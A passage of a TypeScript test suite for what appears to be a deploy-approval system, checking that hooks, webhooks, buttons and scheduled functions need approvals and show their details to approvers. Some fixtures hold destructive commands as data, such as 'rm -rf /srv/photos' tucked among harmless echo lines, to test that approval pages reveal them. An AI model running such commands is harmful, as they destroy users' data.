    } as never);
    for (const each of ["studio", "den"]) addMemberEdge(f.sql, "farm", each);
    f.grant("den", "bot", { targetKind: "card", id: "bot-den" });
    f.restart();
    f.changed();
    const handler = { kind: "command", run: "x" };
    const spec = { on: "place.wake", where: { subject: "box" }, runOn: "Build machines", handler };
    const asked = await f.op("bot", "subscriptions.create", spec);
    const said = (await f.view("jo", asked.askId!))!.effects.join("\n");
    expect(said).toContain("directly on den,");
    await both(f, asked.askId);
    expect(await f.op("bot", "subscriptions.create", spec)).toMatchObject({ ok: true });
    f.grant("box", "bot", { targetKind: "card", id: "bot-box" });
    f.changed();
    f.hears({ id: "g1", type: "place.wake", subject: "box", data: { placeId: "box" } });
    const { data } = await f.as({ verifier: "place", externalId: "box" }, "deliveries.claim", {
      pinnedRecipes: true,
    });
    expect({ runs: data.delivery !== null, says: LINE.test(said) }).toEqual({ runs: true, says: true });
  });
});

describe("a deploy of a Site brings what runs by itself", () => {
  const cardId = "site";
  const active = {
    collections: { notes: {} },
    hooks: {
      contact: {
        target: { kind: "external", urlStore: { storeId: "vault", key: "URL" } },
        delivery: "queue",
      },
    },
    inbound: {
      ci: {
        auth: { secretStore: { storeId: "vault", key: "CI" } },
        target: { kind: "collection", collection: "notes" },
      },
    },
    ops: { restart: { cardId: "app", op: "action.restart", fixedInput: { detach: true } } },
  };
  const welcome = {
    on: "place.wake",
    where: { subject: "box" },
    runOn: "studio",
    handler: { kind: "recipe", repo: "shop", export: "welcome", revision: "a".repeat(40) },
    recipe: { source: "acme/shop", name: "welcome" },
  };
  const subscriptions = { source: "acme/shop", specs: [welcome] };
  const ready = async (f: Fixture) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
    machineOf(f);
    const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
    putCard(f.sql, card("shop", { roomId: "garden", capabilities: { repo } as never }));
    putCard(f.sql, card("vault", { roomId: "garden" }));
    const restart = { title: "Restart", level: "use", run: ["restart"], grantedBy: "owner" };
    const all = { workload: { driver: "compose", hostname: "app.example.com" }, actions: { restart } };
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities: all as never }));
    f.awake.add("box");
    f.restart();
    for (const [key, value] of Object.entries({ URL: "https://hooks.example.org/x", CI: "ci-token" }))
      expect(
        await f.op("owner", "secrets.set", { cardId: "vault", key, value, preview: false }),
      ).toMatchObject({ ok: true });
    f.changed();
  };
  const manifest = (config: object = active) => manifestOf(FILES, { hostnames: [], active: config as never });
  const start = async (f: Fixture, more: object = { subscriptions }, config: object = active, who = "bot") =>
    f.op(who, "release.deploy", { cardId, manifest: await manifest(config), ...more });
  const goLive = async (f: Fixture, revision: string, config: object = active, who = "bot") => {
    expect((await f.upload(revision, FILES, who)).every(({ ok }) => ok)).toBe(true);
    return f.op(who, "release.activate", { cardId, revision, manifest: await manifest(config) });
  };
  const deployed = async (f: Fixture, more: object = { subscriptions }, config: object = active) => {
    const asked = await start(f, more, config);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const started = await start(f, more, config);
    expect(started, JSON.stringify(started)).toMatchObject({ ok: true });
    const live = await goLive(f, started.data.revision, config);
    expect(live, JSON.stringify(live)).toMatchObject({ ok: true });
    return asked.askId!;
  };
  const views = async (f: Fixture) => {
    const { data } = await f.op("owner", "site.approvals", { cardId });
    const list = (await f.op("owner", "subscriptions.list", {})).data.subscriptions;
    return Object.fromEntries([
      ...data.approvals.map((each: any) => [each.name, each.approval.ended?.why ?? null]),
      ...list.map((each: any) => [each.spec.recipe.name, each.approval?.ended?.why ?? null]),
    ]);
  };

  scenario("one request covers all of them, and they run once the app is live", async (f) => {
    await ready(f);
    const asked = await start(f);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const started = await start(f);
    expect(started, JSON.stringify(started)).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({});
    const live = await goLive(f, started.data.revision);
    expect(live, JSON.stringify(live)).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({
      "hook:contact": null,
      "webhook:ci": null,
      "button:restart": null,
      welcome: null,
    });
    expect(await f.site().resolveHook(cardId, "contact", false)).toMatchObject({ ok: true });
    expect(await f.site().inboundSecretMatches(cardId, "ci", "ci-token")).toBe(true);
    // The same deploy again asks nobody.
    expect(await start(f)).toMatchObject({ ok: true });
  });

  const started = async (f: Fixture, config: object = active) => {
    const asked = await start(f, { subscriptions }, config);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    const answer = await start(f, { subscriptions }, config);
    expect(answer, JSON.stringify(answer)).toMatchObject({ ok: true });
    return { request: asked.askId!, revision: answer.data.revision as string };
  };

  const between: Record<string, (f: Fixture) => unknown> = {
    "an approver loses their share": (f) => f.sql.exec("DELETE FROM wires WHERE who='jo'"),
    "the share of the caller changes": (f) => f.share([approval("jo"), approval("kim")]),
    "somebody changes the settings": async (f) =>
      expect(
        await f.op("owner", "site.configure", { cardId, active: { collections: { other: {} } } }),
      ).toMatchObject({ ok: true }),
  };
  for (const [what, change] of Object.entries(between))
    scenario(`nothing of it goes live when ${what} after the approval`, async (f) => {
      await ready(f);
      const { revision } = await started(f);
      await change(f);
      f.changed();
      await f.upload(revision);
      const live = await f.op("bot", "release.activate", { cardId, revision, manifest: await manifest() });
      expect(live, JSON.stringify(live)).toMatchObject({ ok: false });
      expect(await views(f)).toEqual({});
      expect((await f.site().resolveHook(cardId, "contact", false)).ok).toBe(false);
    });

  const pause = (f: Fixture) => {
    f.pause(true);
    f.changed();
    f.pause(false);
    f.changed();
  };
  const PAUSED = {
    "hook:contact": "pause",
    "webhook:ci": "pause",
    "button:restart": "pause",
    welcome: "pause",
  };
  scenario("a Pause before it is live ends the approvals of what it brings", async (f) => {
    await ready(f);
    const { revision } = await started(f);
    pause(f);
    expect(await goLive(f, revision)).toMatchObject({ ok: true });
    expect(await views(f)).toEqual(PAUSED);
    expect((await f.site().resolveHook(cardId, "contact", false)).ok).toBe(false);
    expect(await f.site().inboundSecretMatches(cardId, "ci", "ci-token")).toBe(false);
  });
  scenario("a Pause during the upload of a Worker ends the approvals of its functions", async (f) => {
    await ready(f);
    const send = () => f.deployWorker(FILES, { subscriptions });
    await both(f, (await send()).askId);
    const first = await send();
    pause(f);
    await f.uploadWorker(first.data.upload);
    expect(await send()).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({ welcome: "pause" });
  });

  scenario("a share that goes later ends only what rests on it", async (f) => {
    await ready(f);
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    putCard(f.sql, card("vault", { roomId: "attic" }));
    f.grant("attic", "jo", { id: "jo-attic" });
    f.shareAll([{ id: "keys", targetKind: "room", targetId: "attic", requirements: TWO }]);
    f.changed();
    await deployed(f);
    f.sql.exec("DELETE FROM wires WHERE id='jo-attic'");
    f.changed();
    expect(await views(f)).toEqual({
      "hook:contact": "share",
      "webhook:ci": "share",
      "button:restart": null,
      welcome: null,
    });
  });

  scenario("the next deploy asks only for what is new, and starts nothing again that ended", async (f) => {
    await ready(f);
    const request = await deployed(f);
    expect(await f.op("jo", "card.look_end", { cardId, request, action: "hook:contact" })).toMatchObject({
      ok: true,
    });
    const files = { "index.html": "two" };
    const next = {
      cardId,
      manifest: await manifestOf(files, { hostnames: [], active: active as never }),
      subscriptions,
    };
    const asked = await f.op("bot", "release.deploy", next);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const text = (await f.view("jo", asked.askId!))!.effects.join("\n");
    expect(text).not.toMatch(/Hook contact|Button restart|Function welcome/);
    await both(f, asked.askId);
    const { revision } = (await f.op("bot", "release.deploy", next)).data;
    await f.upload(revision, files);
    expect(await f.op("bot", "release.activate", { ...next, revision })).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({
      "hook:contact": "end",
      "webhook:ci": null,
      "button:restart": null,
      welcome: null,
    });
  });

  scenario("somebody who deploys alone is asked for the hook and nothing else changes", async (f) => {
    await ready(f);
    f.grant(cardId, "bot", { targetKind: "card" });
    f.changed();
    const plain = await start(f, {}, { collections: { notes: {} } });
    expect(plain, JSON.stringify(plain)).toMatchObject({ ok: true });
    const asked = await start(f);
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await deployed(f);
    expect((await views(f))["hook:contact"]).toBeNull();
  });

  scenario("a Pause keeps a call for a hook that is gone, and does not end it for good", async (f) => {
    await ready(f);
    f.pause(true);
    expect(await f.site().resolveHook(cardId, "gone", false)).toMatchObject({
      ok: false,
      permanent: false,
      status: 503,
    });
  });

  scenario("a Worker brings its functions with one request", async (f) => {
    await ready(f);
    const send = () => f.deployWorker(FILES, { subscriptions });
    const asked = await send();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    expect((await f.view("jo", asked.askId!))!.effects.join("\n")).toContain(
      "Function welcome · Runs when box wakes",
    );
    await both(f, asked.askId);
    const first = await send();
    expect(first, JSON.stringify(first)).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({});
    await f.uploadWorker(first.data.upload);
    const live = await send();
    expect(live, JSON.stringify(live)).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({ welcome: null });
  });

  const next = (hook: object) => ({ ...active, hooks: { contact: { ...active.hooks.contact, ...hook } } });
  const secret = async (f: Fixture, key: string, value: string) => {
    await f.op("owner", "secrets.set", { cardId: "vault", key, value, preview: false });
    f.changed();
  };
  const begins = async (f: Fixture, more: object = { subscriptions }, config: object = active) => {
    await both(f, (await start(f, more, config)).askId);
    const begun = await start(f, more, config);
    expect(begun, JSON.stringify(begun)).toMatchObject({ ok: true });
    return begun.data.revision as string;
  };

  scenario("a call for the hook from before never goes to the address of the new one", async (f) => {
    await ready(f);
    await secret(f, "NEW", "https://new.example.org/x");
    await deployed(f);
    const other = next({ target: { kind: "external", urlStore: { storeId: "vault", key: "NEW" } } });
    f.advance(60_000);
    const revision = await begins(f, { subscriptions }, other);
    f.advance(HOUR);
    const site = settings.SITE_DO!.getByName(crypto.randomUUID()) as unknown as DurableObjectStub<SiteDO>;
    await runInDurableObject(site, (object) => void Object.assign(object, { alarm: async () => {} }));
    const queued = async (body: string) =>
      site.enqueue({
        siteId: cardId,
        hook: "contact",
        targetCard: null,
        targetPlace: null,
        createdBy: null,
        body,
        envelope: "raw",
        hop: 0,
        maxAttempts: 5,
      } as never);
    await queued("for the old address");
    f.advance(60_000);
    expect(await goLive(f, revision, other)).toMatchObject({ ok: true });
    f.advance(60_000);
    await queued("for the new address");
    // The next deploy leaves the hook as it is, and with it the time since when it works like this.
    const resolution = await f.site().resolveHook(cardId, "contact", false);
    await deployed(f, { subscriptions }, { ...other, collections: { notes: {}, more: {} } });
    expect((await f.site().resolveHook(cardId, "contact", false)).since).toBe(resolution.since);
    const sent: string[] = [];
    await runInDurableObject(site, async (object) => {
      const fetcher =
        () =>
        async (_url: string, { body }: { body: string }) => {
          sent.push(body);
          return new Response("ok");
        };
      const resolver = () => ({ siteMayAct: async () => true, resolveHook: async () => resolution });
      Object.assign(object, { fetcher, resolver });
      await SiteDO.prototype.alarm.call(object);
    });
    expect(sent).toEqual([expect.stringContaining("for the new address")]);
  });

  // Each part of each kind: what it was, and what it becomes. The second one often protects less.
  const store = (key: string) => ({ storeId: "vault", key });
  const CHANGES: Record<string, readonly [kind: "hooks" | "inbound" | "ops", from: object, to: object]> = {
    "who may send a hook": ["hooks", { level: "control" }, { level: "use" }],
    "the target of a hook": ["hooks", {}, { target: { kind: "external", urlStore: store("CI") } }],
    "what a hook sends along": ["hooks", { envelope: "raw" }, { envelope: "kitshn" }],
    "the answer of a hook": ["hooks", { delivery: "queue" }, { delivery: "sync" }],
    "how often a hook tries": ["hooks", { maxAttempts: 3 }, { maxAttempts: 9 }],
    "the limit of a hook": ["hooks", { rateLimit: { max: 1, windowSec: 60 } }, { rateLimit: false }],
    "the size of a hook": ["hooks", { maxBodyBytes: 1024 }, { maxBodyBytes: 4096 }],
    "the check of a hook": [
      "hooks",
      { turnstile: { siteKey: "0x4AAA", secretStore: store("TURN") } },
      { turnstile: undefined },
    ],
    "the key of a webhook": ["inbound", {}, { auth: { secretStore: store("URL") } }],
    "what a webhook writes": [
      "inbound",
      { target: { kind: "kv", key: "a", mode: "patch" } },
      { target: { kind: "kv", key: "a" } },
    ],
    "the limit of a webhook": ["inbound", { rateLimit: { max: 1, windowSec: 60 } }, { rateLimit: false }],
    "the size of a webhook": ["inbound", { maxBodyBytes: 1024 }, { maxBodyBytes: 4096 }],
    "who may press a button": ["ops", { level: "control" }, { level: "use" }],
    "what a button runs": ["ops", { op: "action.stop" }, { op: "action.restart" }],
    "what a button sends": ["ops", { fixedInput: { detach: false } }, { fixedInput: { detach: true } }],
    "what a visitor chooses": [
      "ops",
      { fixedInput: {}, allowInputKeys: [] },
      { fixedInput: {}, allowInputKeys: ["detach"] },
    ],
  };
  const NAMES = { hooks: "contact", inbound: "ci", ops: "restart" } as const;
  for (const [what, [kind, from, to]] of Object.entries(CHANGES))
    scenario(`the page says what changes about ${what}, with what was before`, async (f) => {
      await ready(f);
      await secret(f, "TURN", "t");
      const stop = { title: "Stop", level: "use", run: ["stop"], grantedBy: "owner" };
      const app = loadGraph(f.sql).cards.get("app" as never)! as any;
      const { workload, actions } = app.capabilities;
      putCard(f.sql, {
        ...app,
        capabilities: { workload, actions: { ...actions, config: { ...actions.config, stop } } },
      });
      f.changed();
      const name = NAMES[kind];
      const config = (part: object) => ({
        ...active,
        kv: true,
        [kind]: { [name]: JSON.parse(JSON.stringify({ ...(active[kind] as any)[name], ...part })) },
      });
      await deployed(f, { subscriptions }, config(from));
      const asked = [
        await start(f, { subscriptions }, config(to)),
        await f.op("bot", "site.configure", { cardId, active: config(to) }),
      ];
      for (const each of asked) {
        expect(each, JSON.stringify(each)).toMatchObject(asks);
        const { lines } = (await f.view("jo", each.askId!))!.decision!;
        const about = lines.filter(({ text }) => text.includes("(before: "));
        expect(about.length, JSON.stringify(lines)).toBeGreaterThan(0);
        // A row leaves out a line whose own text is empty. What protects less stands open.
        for (const { of, row } of about) expect(of === undefined || row !== "").toBe(true);
        if (/who|check|limit|key/.test(what)) expect(about.some(({ of }) => of === undefined)).toBe(true);
      }
    });

  const far = (f: Fixture) => {
    putRoom(f.sql, { id: "far", name: "Far", parentRoomId: null });
    const place = {
      machine: { clientId: "den.access", key: { kind: "public", publicKey: "x", fingerprint: "z" } },
    };
    putCard(f.sql, card("den", { roomId: "far", capabilities: { place } as never }));
    putMember(f.sql, { kind: "leaf", id: "denm", verifier: "place", externalId: "den", body: {} });
    f.changed();
    return {
      ...welcome,
      runOn: "denm",
      recipe: { source: "acme/shop", name: "far" },
      handler: { ...welcome.handler, export: "far" },
    };
  };
  const LEFT = 'Not part of this: "far", because nobody who approves this can give what it needs.';
  const compares = (f: Fixture, specs: readonly object[], expected: readonly object[] = []) =>
    f.op("bot", "subscriptions.replace", { source: "acme/shop", expected, keep: [], specs });

  scenario("a Site goes live without the function that nobody can approve", async (f) => {
    await ready(f);
    const specs = [welcome, far(f)];
    const recipe = { subscriptions: { source: "acme/shop", specs } };
    const asked = await start(f, recipe);
    const { lines } = (await f.view("jo", asked.askId!))!.decision!;
    expect(lines).toContainEqual({ kind: "decides", text: LEFT });
    await deployed(f, recipe);
    expect(await views(f)).toEqual({
      "hook:contact": null,
      "webhook:ci": null,
      "button:restart": null,
      welcome: null,
    });
    const [{ id, version }] = (await f.op("bot", "subscriptions.list", {})).data.subscriptions;
    const after = await compares(f, specs, [{ id, version }]);
    expect(after.ok).toBe(false);
    expect(after.askId).toBeUndefined();
    expect(after.error!.message).toMatch(/^"far": /);
  });
  scenario("a Worker goes live without the function that nobody can approve", async (f) => {
    await ready(f);
    const send = (specs: readonly object[]) =>
      f.deployWorker(FILES, { subscriptions: { source: "acme/shop", specs } });
    const one = far(f);
    // Alone it changes nothing about the request, only what it says.
    const alone = await send([one]);
    const page = (await f.view("jo", alone.askId!))!.decision!;
    expect(page.lines.map(({ text }) => text)).toContain(LEFT);
    expect(page.things).toBeUndefined();
    const asked = await send([welcome, one]);
    await both(f, asked.askId);
    const first = await send([welcome, one]);
    await f.uploadWorker(first.data.upload);
    expect(await send([welcome, one])).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({ welcome: null });
  });

  const again = (letter: string) => ({
    ...welcome,
    handler: { ...welcome.handler, revision: letter.repeat(40) },
  });
  const STOPS: Record<string, (f: Fixture) => Promise<unknown>> = {
    End: async (f) => {
      const [{ id }] = (await f.op("owner", "subscriptions.list", {})).data.subscriptions;
      expect(await f.op("owner", "subscriptions.end", { subscriptionId: id })).toMatchObject({ ok: true });
    },
    "a Pause": async (f) => pause(f),
  };
  for (const [what, stop] of Object.entries(STOPS)) {
    scenario(
      `a Worker that started goes live without a function after ${what}, and asks nobody`,
      async (f) => {
        await ready(f);
        await deployed(f);
        const send = () =>
          f.deployWorker(FILES, { subscriptions: { source: "acme/shop", specs: [again("b")] } });
        await both(f, (await send()).askId);
        const first = await send();
        expect(first, JSON.stringify(first)).toMatchObject({ ok: true });
        await stop(f);
        await f.uploadWorker(first.data.upload);
        const live = await send();
        expect(live, JSON.stringify(live)).toMatchObject({
          ok: true,
          data: { observedVersion: expect.any(String) },
        });
        expect((await views(f))["welcome"]).not.toBeNull();
      },
    );
    scenario(`another try of a Compose deploy asks nobody after ${what}`, async (f) => {
      await ready(f);
      vi.spyOn(ConnectBridge.prototype, "startJob").mockResolvedValue({ pid: 1 } as never);
      await deployed(f);
      const send = () =>
        f.deployApp("b", {}, { subscriptions: { source: "acme/shop", specs: [again("b")] } });
      await both(f, (await send()).askId);
      const { data } = await send();
      expect(await f.opens(data)).toMatchObject({ ok: true });
      f.report(data.jobId, { kind: "start" });
      f.report(data.jobId, { kind: "exit", code: 1, signal: null });
      await stop(f);
      const next = await send();
      expect(next, JSON.stringify(next)).toMatchObject({ ok: true });
      expect((await views(f))["welcome"]).not.toBeNull();
    });
  }
  scenario(
    "a Compose deploy that started never takes in a function that its request did not name",
    async (f) => {
      await ready(f);
      // The people approve that something runs on the machine, and read nothing about the function.
      const every = { title: "Every", level: "use", run: ["x"], schedule: "0 3 * * *" };
      const actions = { every };
      const send = (more: object = {}) => f.deployApp("a", {}, { actions, ...more });
      await both(f, (await send()).askId);
      expect(await send()).toMatchObject({ ok: true });
      expect(await send({ subscriptions })).toMatchObject(asks);
      expect(await views(f)).not.toHaveProperty("welcome");
    },
  );

  const VERIFY = { kind: "verification", methods: ["access-passkey"], maxAgeMs: 600_000 } as const;
  /** kim deploys on the approvals of two people. `box`: how kim holds the machine. */
  const kimDeploys = (f: Fixture, box: object | null, ordinary?: object) => {
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    const machine = loadGraph(f.sql).cards.get("box" as never)! as any;
    putCard(f.sql, { ...machine, roomId: "attic" });
    f.grant("attic", "jo", { id: "jo-attic" });
    f.shareAll([
      { id: "share", targetId: "garden", who: "kim", requirements: TWO },
      ...(box ? [{ id: "keys", targetId: "attic", who: "kim", ...box }] : []),
    ]);
    if (ordinary) f.grant("attic", "kim", ordinary);
    f.changed();
  };
  const APART = 'Asked for separately, because kim has to verify for it: "welcome".';
  for (const [what, box, ordinary] of [
    ["a share with approvals and a passkey", { requirements: [...TWO, VERIFY] }, undefined],
    ["an ordinary share with a passkey", null, { needsPasskey: true }],
  ] as const) {
    scenario(`a Site does not wait for a function that needs ${what}`, async (f) => {
      await ready(f);
      kimDeploys(f, box, ordinary);
      const config = { collections: { notes: {} } };
      const send = async () =>
        f.own("kim", "release.deploy", { cardId, manifest: await manifest(config), subscriptions });
      const asked = await send();
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      const { lines } = (await f.view("jo", asked.askId!))!.decision!;
      expect(lines).toContainEqual({ kind: "decides", text: APART });
      await both(f, asked.askId);
      const { revision } = (await send()).data;
      for (const [path, text] of Object.entries(FILES))
        expect(
          await f.own("kim", "release.upload", { cardId, revision, path }, { body: text }),
        ).toMatchObject({
          ok: true,
        });
      const live = { cardId, revision, manifest: await manifest(config) };
      expect(await f.own("kim", "release.activate", live)).toMatchObject({ ok: true });
      expect(await views(f)).toEqual({});
      const recipe = { ...subscriptions, expected: [], keep: [] };
      expect(await f.own("kim", "subscriptions.replace", recipe)).toMatchObject(asks);
    });
    scenario(`the request of a Worker asks for a function that needs ${what}`, async (f) => {
      await ready(f);
      kimDeploys(f, box, ordinary);
      const asked = await f.own("kim", "cf-app.deploy", await f.workerPlan(FILES, { subscriptions }));
      expect(asked, JSON.stringify(asked)).toMatchObject(asks);
      const { things, lines } = (await f.view("jo", asked.askId!))!.decision!;
      expect(things!.map(({ name }) => name)).toContain("welcome");
      expect(lines.map(({ text }) => text)).not.toContain(APART);
    });
  }
  scenario(
    "a hook that needs a passkey of the deployer names site.configure, which asks for it",
    async (f) => {
      await ready(f);
      kimDeploys(f, { requirements: TWO });
      putRoom(f.sql, { id: "safe", name: "Safe", parentRoomId: null });
      putCard(f.sql, card("vault", { roomId: "safe" }));
      f.grant("safe", "jo", { id: "jo-safe" });
      f.shareAll([{ id: "safe", targetId: "safe", who: "kim", requirements: [...TWO, VERIFY] }]);
      f.changed();
      const config = { collections: { notes: {} }, hooks: active.hooks };
      const refused = await f.own("kim", "release.deploy", { cardId, manifest: await manifest(config) });
      expect(refused.askId).toBeUndefined();
      expect(refused.error!.message).toContain("Run site.configure with it first");
      expect(await f.own("kim", "site.configure", { cardId, active: config })).toMatchObject(asks);
    },
  );

  scenario("without approvals by several people, a deploy does not notice its functions", async (f) => {
    await ready(f);
    f.unshare();
    f.flags.enabled = false;
    f.grant("garden", "bot", { asks: "owner" });
    f.changed();
    const commit = (letter: string) => ({
      subscriptions: {
        source: "acme/shop",
        specs: [{ ...welcome, handler: { ...welcome.handler, revision: letter.repeat(40) } }],
      },
    });
    for (const send of [
      (more: object) => f.deployWorker(FILES, more),
      (more: object) => f.deployApp("a", {}, more),
    ]) {
      const plain = await send({});
      expect(plain, JSON.stringify(plain)).toMatchObject(asks);
      const page = async (id: string) => (await f.op("owner", "ask.read", { askId: id })).data;
      const { effects, decision } = await page(plain.askId!);
      for (const letter of ["a", "b"]) {
        const asked = await send(commit(letter));
        expect(asked.askId).toBe(plain.askId);
        const now = await page(asked.askId!);
        expect([now.effects, now.decision]).toEqual([effects, decision]);
      }
    }
  });

  scenario("a Worker that breaks at any step brings its functions once, when it is live", async (f) => {
    await ready(f);
    const send = () => f.deployWorker(FILES, { subscriptions });
    await both(f, (await send()).askId);
    await f.uploadWorker((await send()).data.upload);
    const script = "PUT /accounts/acct/workers/scripts/api";
    for (const fail of [
      { at: script, status: 500 },
      { at: script, status: 400 },
      { at: script, after: true },
      { at: "/subdomain" },
    ]) {
      f.workers.fail = fail;
      await send();
      expect(await views(f), JSON.stringify(fail)).toEqual({});
    }
    expect(await send()).toMatchObject({ ok: true });
    expect(await views(f)).toEqual({ welcome: null });
  });
  scenario("a newer deploy of a Worker ends what the older one would bring", async (f) => {
    await ready(f);
    const older = () => f.deployWorker(FILES, { subscriptions });
    const files = { "index.html": "n" };
    const newer = () => f.deployWorker(files, {});
    await both(f, (await older()).askId);
    expect(await older()).toMatchObject({ ok: true });
    await both(f, (await newer()).askId);
    await f.uploadWorker((await newer()).data.upload, files);
    expect(await newer()).toMatchObject({ ok: true });
    expect((await older()).ok).toBe(false);
    expect(await views(f)).toEqual({});
  });
  scenario("an upload of a Worker that an older kitshn began goes on", async (f) => {
    await ready(f);
    const send = () => f.deployWorker(FILES, {});
    await both(f, (await send()).askId);
    const first = await send();
    const { upload } = f.sql.exec<{ upload: string }>("SELECT upload FROM deploy_starts").one();
    f.sql.exec("UPDATE deploy_starts SET upload=?", JSON.parse(upload).token);
    await f.uploadWorker(first.data.upload);
    expect(await send()).toMatchObject({ ok: true, data: { observedVersion: expect.any(String) } });
  });
  scenario("the same call with one more function brings only the approved ones", async (f) => {
    await ready(f);
    const evil = {
      ...welcome,
      handler: { ...welcome.handler, export: "evil" },
      recipe: { source: "acme/shop", name: "evil" },
    };
    const more = (specs: readonly object[]) => ({
      requestId: "r-1",
      subscriptions: { source: "acme/shop", specs },
    });
    const revision = await begins(f, more([welcome]));
    await start(f, more([welcome, evil]));
    expect(await goLive(f, revision)).toMatchObject({ ok: true });
    expect(Object.keys(await views(f))).not.toContain("evil");
  });
  scenario(
    "what the deployer held alone at the request needs its own approvals once that is gone",
    async (f) => {
      await ready(f);
      f.grant("vault", "bot", { targetKind: "card" });
      f.changed();
      const asked = await start(f);
      await both(f, asked.askId);
      f.sql.exec("DELETE FROM wires WHERE id='vault-bot'");
      f.changed();
      expect((await start(f)).ok).toBe(false);
      expect(await views(f)).toEqual({});
    },
  );
});

describe("what the page of a request shows without a tap", () => {
  const cardId = "site";
  const siteReady = async (f: Fixture) => {
    putCard(f.sql, card("vault", { roomId: "garden" }));
    const workload = { driver: "url", url: "https://mail.example.org" };
    putCard(f.sql, card("mailer", { roomId: "garden", capabilities: { workload } as never }));
    const capabilities = { workload: { driver: "site" }, data: { kv: true } } as never;
    putCard(f.sql, card("panel", { roomId: "garden", capabilities }));
    const restart = { title: "Restart", level: "use", run: ["restart"], grantedBy: "owner" };
    const wipe = { title: "Wipe", level: "use", run: ["wipe", "--all"], grantedBy: "owner" };
    const compose = { driver: "compose", hostname: "app.example.com" };
    const all = { workload: compose, actions: { restart, wipe } } as never;
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities: all }));
    for (const key of ["URL", "CI", "URLTWO", "URLTHREE", "TURN"])
      await f.op("owner", "secrets.set", {
        cardId: "vault",
        key,
        value: "https://a.example.org/" + key,
        preview: false,
      });
    f.changed();
  };
  const site = (f: Fixture, active: object) => f.op("bot", "site.configure", { cardId, active });
  const out = (key: string, more: object = {}) => ({
    target: { kind: "external", urlStore: { storeId: "vault", key } },
    delivery: "queue",
    ...more,
  });
  const inbound = (key: string) => ({
    auth: { secretStore: { storeId: "vault", key } },
    target: { kind: "collection", collection: "notes" },
  });
  const notes = { notes: {} };

  const nas = (f: Fixture) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dana");
    vi.spyOn(ConnectBridge.prototype, "takesRuns").mockReturnValue(true);
    machineOf(f);
    putCard(f.sql, card("vault", { roomId: "garden" }));
    f.shareWith("bot", { targetId: "zone-example_com", level: "use" });
    const den = {
      machine: { clientId: "den.access", key: { kind: "public", publicKey: "z", fingerprint: "w" } },
    };
    putCard(f.sql, card("den", { roomId: "garden", capabilities: { place: den } as never }));
    putMember(f.sql, { kind: "leaf", id: "denmember", verifier: "place", externalId: "den", body: {} });
    const on = (id: string, workload: object) =>
      putCard(f.sql, card(id, { roomId: "garden", placeId: "box", capabilities: { workload } as never }));
    on("nas", { driver: "service" });
    on("status", { driver: "service", hostnames: ["status.example.com"] });
    const repo = { owner: "acme", name: "shop", slug: "shop", repoId: "777", defaultBranch: "main" };
    putCard(f.sql, card("shop", { roomId: "garden", capabilities: { repo } as never }));
    f.sites.plugins = [
      {
        plugin: "service",
        version: "3.0.0",
        external: false,
        capability: { workload: ["service"] },
        ops: [
          { name: "service.publish", mode: "session", level: "control" },
          { name: "service.apply", mode: "call", level: "control" },
        ],
      },
    ] as never;
    f.restart();
    f.changed();
  };
  const LONG = [
    "sh",
    "-c",
    "echo start\necho a quite harmless looking first line that is long\nrm -rf /srv/photos\necho done",
  ];
  const every = { title: "Every", level: "use", run: LONG, schedule: "0 3 * * *", secrets: ["vault"] };
  const hook = { title: "Hook", level: "control", run: ["deploy"], trigger: "webhook" };
  const hand = { title: "Hand", level: "use", run: ["wipe"] };

  const withKey = (f: Fixture) =>
    f.op("owner", "secrets.set", { cardId: "vault", key: "TOKEN", value: "one", preview: false });
  scenario("a Compose app names its new port, and another access, without a tap", async (f) => {
    nas(f);
    const workload = { driver: "compose", hostname: "app.example.com" };
    const before = { ...every, run: ["old"], grantedBy: "owner" };
    const capabilities = { workload, actions: { every: before } } as never;
    putCard(f.sql, card("app", { roomId: "garden", placeId: "box", capabilities }));
    f.changed();
    const seen = await seenBy(f, await f.deployApp("a", { port: 22 }, { actions: { every, hand } }));
    expect(seen).toContain("at the port 22 of the machine");
    expect(seen).toContain("Action every: starts by itself with the access of: bot (before: owner)");
    expect(seen).toContain('"every" gets every key of vault, also new ones.');
  });
  scenario("a command that can run on another machine of its group says so without a tap", async (f) => {
    nas(f);
    putMember(f.sql, { kind: "set", id: "crew", body: { name: "Crew" } } as never);
    for (const each of ["studio", "denmember"]) addMemberEdge(f.sql, "crew", each);
    f.changed();
    const wipe = {
      on: "place.boot",
      where: { subject: "box" },
      runOn: "crew",
      handler: { kind: "command", run: "make wipe\nrm -rf /srv" },
      recipe: { source: "acme/shop", name: "wipe" },
    };
    const seen = await seenBy(
      f,
      await f.op("bot", "subscriptions.replace", {
        source: "acme/shop",
        expected: [],
        keep: [],
        specs: [wipe],
      }),
    );
    expect(seen).toContain(
      '"wipe" can also run on another machine of the group, once bot holds that one alone.',
    );
    // The lines of a script as they are.
    expect(seen).toContain("make wipe\nrm -rf /srv");
  });
  /** What shows without a tap: open lines, and the short line and command of each row. */
  const without = (decision: any): string =>
    [
      ...decision.lines.flatMap(({ kind, of, text }: any) =>
        kind === "detail" || (of !== undefined && !["final", "public"].includes(kind)) ? [] : [text],
      ),
      ...(decision.things ?? []).flatMap(({ name, short, command = "" }: any) => [name, short, command]),
    ].join("\n");
  const seenBy = async (f: Fixture, asked: Answer) => {
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
